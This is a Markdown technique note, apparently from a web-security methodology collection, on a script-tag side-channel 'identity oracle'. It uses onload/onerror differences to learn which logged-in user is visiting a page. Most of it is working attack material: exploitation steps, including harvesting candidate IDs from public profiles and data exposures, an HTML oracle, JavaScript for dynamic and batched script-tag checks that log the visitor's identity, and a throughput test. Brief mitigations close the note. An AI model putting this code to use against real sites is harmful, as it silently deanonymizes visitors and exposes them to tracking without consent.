# Script Tag Response Format Side-Channel Identity Oracle

## Overview

API endpoints returning structurally different responses based on whether user-supplied identifier matches authenticated session → exploitable via `<script>` tag side channel. CORS blocks XHR body reads but `<script src>` fires `onload`/`onerror` based on whether browser JS parser accepts response — binary oracle. 400–500 checks/second via HTTP/2 multiplexing; 60-second page visit checks tens of thousands of UIDs with no user interaction.

---

## Indicators

- Endpoint accepts user identifier (`__user`, `uid`, `account_id`) as URL parameter
- Response format (body, magic prefix, `Content-Type`) differs based on whether param matches authenticated session
- CORS headers block XHR reads but endpoint loadable as `<script>` tag
- No rate limiting; HTTP/2 support

Magic prefix patterns:
```
for(;;);        # Some large platforms — poisons JSON as JavaScript
)]}',\n         # Angular/Google APIs
while(1);       # Alternative infinite-loop prefix
```

---

## Exploitation

1. Find endpoint where response body or `Content-Type` changes based on UID match vs. non-match while authenticated
2. Confirm `<script>` tag oracle — load with known-matching and known-non-matching UIDs
3. Compile candidate UID list — public profiles, prior data exposures, predictable ID ranges
4. Inject parallel `<script>` tags — HTTP/2 multiplexing
5. `onload` = match; `onerror` = no match

---

## Example Requests and Responses

### Response format divergence

```
# __user matching logged-in session:
GET /ajax/pagelet/generic.php/...?__user=123456&__a=1
→ Response: {"payload": {...}, "error": 0}
   Content-Type: application/json
   # Pure JSON → browser JS parser raises SyntaxError → onerror fires

# __user NOT matching logged-in session:
GET /ajax/pagelet/generic.php/...?__user=999999&__a=1
→ Response: for(;;);{"payload": {...}, "error": 0}
   Content-Type: text/javascript
   # Magic prefix → valid (infinite loop) JS → onload fires
```

> Note: exact onload/onerror mapping depends on endpoint. Confirm empirically.

### Core oracle

```html
<script
  src="https://api.target.example.com/ajax/pagelet/generic.php/...?__user=TARGET_UID&__a=1"
  onload="userMatched(TARGET_UID)"
  onerror="userNotMatched(TARGET_UID)"
></script>
```

### Dynamic script tag

```javascript
function checkUID(uid, callback) {
    var script = document.createElement('script');
    script.src = 'https://api.target.example.com/ajax/pagelet/generic.php/...?' +
        '__user=' + uid + '&__a=1';
    script.onload = function() { callback(uid, true); };
    script.onerror = function() { callback(uid, false); };
    document.head.appendChild(script);
}
```

### Batch check

```javascript
candidates.forEach(function(uid) {
    checkUID(uid, function(id, isMatch) {
        if (isMatch) console.log('Visitor is user: ' + id);
    });
});
```

### Throughput test

```javascript
var startTime = Date.now();
var completed = 0;
for (var i = 0; i < 500; i++) {
    checkUID(100000000000 + i, function(id, isMatch) {
        if (++completed === 500) {
            var elapsed = (Date.now() - startTime) / 1000;
            console.log('Rate: ' + Math.round(500 / elapsed) + ' checks/sec');
            // Expected: ~400–500 checks/sec with HTTP/2
        }
    });
}
```

---

## Key Takeaways

- CORS doesn't protect against `<script>` tag side channels — `onload`/`onerror` signal is enough for binary oracle
- Root cause: response format divergence (different body prefix, `Content-Type`, valid vs. invalid JS) based on authenticated identity
- HTTP/2 multiplexing: hundreds of concurrent checks per connection, large-scale confirmation in single page visit
- Needs candidate UID list; oracle checks membership only
- Mitigations: identical response formats regardless of UID match; `X-Content-Type-Options: nosniff`; consistent `Content-Type`; rate limiting
